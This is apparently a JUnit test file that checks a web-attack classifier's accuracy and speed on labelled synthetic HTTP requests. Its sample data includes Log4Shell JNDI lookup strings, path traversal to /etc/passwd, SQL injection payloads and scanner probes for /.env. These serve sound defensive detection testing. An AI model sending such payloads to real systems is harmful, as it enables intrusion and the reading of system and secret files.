package com.securigen.backend.service;

import com.securigen.backend.model.AttackLog;
import org.junit.jupiter.api.Test;

import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.assertEquals;

class AttackClassifierEvaluationTests {

    private final AttackClassifierService classifier = new AttackClassifierService();

    @Test
    void reportsMetricsForLabeledSyntheticRequests() {
        List<Example> examples = List.of(
                example("LOG4SHELL_PROBE", "GET", "/search?q=%24%7Bjndi%3Aldap%3A%2F%2Fhost%7D"),
                example("LOG4SHELL_PROBE", "GET", "/api?x=%24%7Bjndi%3Armi%3A%2F%2Fhost%7D"),
                example("LOG4SHELL_PROBE", "GET", "/lookup", "${jndi:ldap://host}"),
                example("PATH_TRAVERSAL", "GET", "/../../etc/passwd"),
                example("PATH_TRAVERSAL", "GET", "/%2e%2e%2fetc%2fpasswd"),
                example("PATH_TRAVERSAL", "GET", "/download?file=%252e%252e%252fsecret"),
                example("SQL_INJECTION", "GET", "/search?q=1%20UNION%20SELECT%20name%20FROM%20users"),
                example("SQL_INJECTION", "GET", "/search?q=1%20UNION%20ALL%20SELECT%20name%20FROM%20users"),
                example("SQL_INJECTION", "GET", "/search?q=SELECT%20name%20FROM%20users"),
                example("SQL_INJECTION", "GET", "/search?q=%27%20OR%20%271%27%3D%271"),
                example("AUTH_ATTEMPT", "POST", "/login"),
                example("AUTH_ATTEMPT", "POST", "/admin?next=%2F"),
                example("AUTH_ATTEMPT", "POST", "/api/session"),
                example("WEB_SCANNER", "GET", "/.env"),
                example("WEB_SCANNER", "GET", "/wp-login.php"),
                example("WEB_SCANNER", "GET", "/xmlrpc.php"),
                example("UNCLASSIFIED", "GET", "/"),
                example("UNCLASSIFIED", "GET", "/search?q=books"),
                example("UNCLASSIFIED", "POST", "/feedback"),
                example("UNCLASSIFIED", "GET", "/health")
        );
        Map<String, Map<String, Integer>> confusion = new LinkedHashMap<>();
        int correct = 0;
        for (Example example : examples) {
            String predicted = classifier.classify(example.event());
            confusion.computeIfAbsent(example.expected(), key -> new LinkedHashMap<>())
                    .merge(predicted, 1, Integer::sum);
            if (example.expected().equals(predicted)) {
                correct++;
            }
        }
        double accuracy = (double) correct / examples.size();
        double macroPrecision = 0;
        double macroRecall = 0;
        double macroF1 = 0;
        Set<String> labels = confusion.keySet();
        for (String label : labels) {
            int truePositive = confusion.get(label).getOrDefault(label, 0);
            int actual = confusion.get(label).values().stream().mapToInt(Integer::intValue).sum();
            int predicted = confusion.values().stream()
                    .mapToInt(row -> row.getOrDefault(label, 0)).sum();
            double precision = predicted == 0 ? 0 : (double) truePositive / predicted;
            double recall = actual == 0 ? 0 : (double) truePositive / actual;
            double f1 = precision + recall == 0 ? 0 : 2 * precision * recall / (precision + recall);
            macroPrecision += precision;
            macroRecall += recall;
            macroF1 += f1;
        }
        macroPrecision /= labels.size();
        macroRecall /= labels.size();
        macroF1 /= labels.size();

        for (int warmup = 0; warmup < 500; warmup++) {
            for (Example example : examples) {
                classifier.classify(example.event());
            }
        }
        int measuredEvents = examples.size() * 1000;
        long start = System.nanoTime();
        for (int iteration = 0; iteration < 1000; iteration++) {
            for (Example example : examples) {
                classifier.classify(example.event());
            }
        }
        long elapsedNanos = Math.max(1, System.nanoTime() - start);
        double eventsPerSecond = measuredEvents * 1_000_000_000.0 / elapsedNanos;

        System.out.printf(
                "Synthetic classifier evaluation: accuracy=%.3f, macroPrecision=%.3f, macroRecall=%.3f, "
                        + "macroF1=%.3f, labeledEvents=%d, measuredEvents=%d, rulesPerSecond=%.0f, confusion=%s%n",
                accuracy, macroPrecision, macroRecall, macroF1,
                examples.size(), measuredEvents, eventsPerSecond, confusion);
        assertEquals(1.0, accuracy);
        assertEquals(1.0, macroPrecision);
        assertEquals(1.0, macroRecall);
        assertEquals(1.0, macroF1);
    }

    private Example example(String expected, String method, String path) {
        return example(expected, method, path, "");
    }

    private Example example(String expected, String method, String path, String userAgent) {
        AttackLog event = new AttackLog();
        event.setMethod(method);
        event.setPath(path);
        event.setUserAgent(userAgent);
        return new Example(expected, event);
    }

    private record Example(String expected, AttackLog event) {}
}
